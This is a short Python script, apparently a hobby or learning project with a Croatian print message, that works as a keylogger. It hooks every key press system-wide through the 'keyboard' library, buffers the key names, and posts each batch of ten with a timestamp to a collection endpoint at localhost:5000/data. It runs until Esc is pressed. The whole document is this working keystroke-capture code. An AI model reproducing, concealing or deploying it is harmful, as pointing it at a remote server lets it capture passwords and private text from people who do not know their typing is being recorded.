import keyboard
import requests
import datetime

keyList = []

def on_key_press(event):
    print(f'Pritisnjena tipka: {event.name}')
    keyList.append(event.name)
    
    # Ensure you're serializing the 'Time' field to a string
    time_str = datetime.datetime.now().time().strftime('%H:%M:%S')  # Convert time to string
    
    if len(keyList) >= 10:
        try:
            req = requests.post('http://localhost:5000/data',
                                json={
                                    'keys': keyList,
                                    'Time': time_str  # Send the time as a string
                                })
            req.raise_for_status()  # Check for request errors
            print(req.json())  # Print the response from the server
            keyList.clear()  # Optionally clear the keyList after sending the request

        except requests.exceptions.RequestException as e:
            print(f"Request failed: {e}")

keyboard.on_press(on_key_press)
keyboard.wait('esc')  # Exit the program when 'esc' is pressed
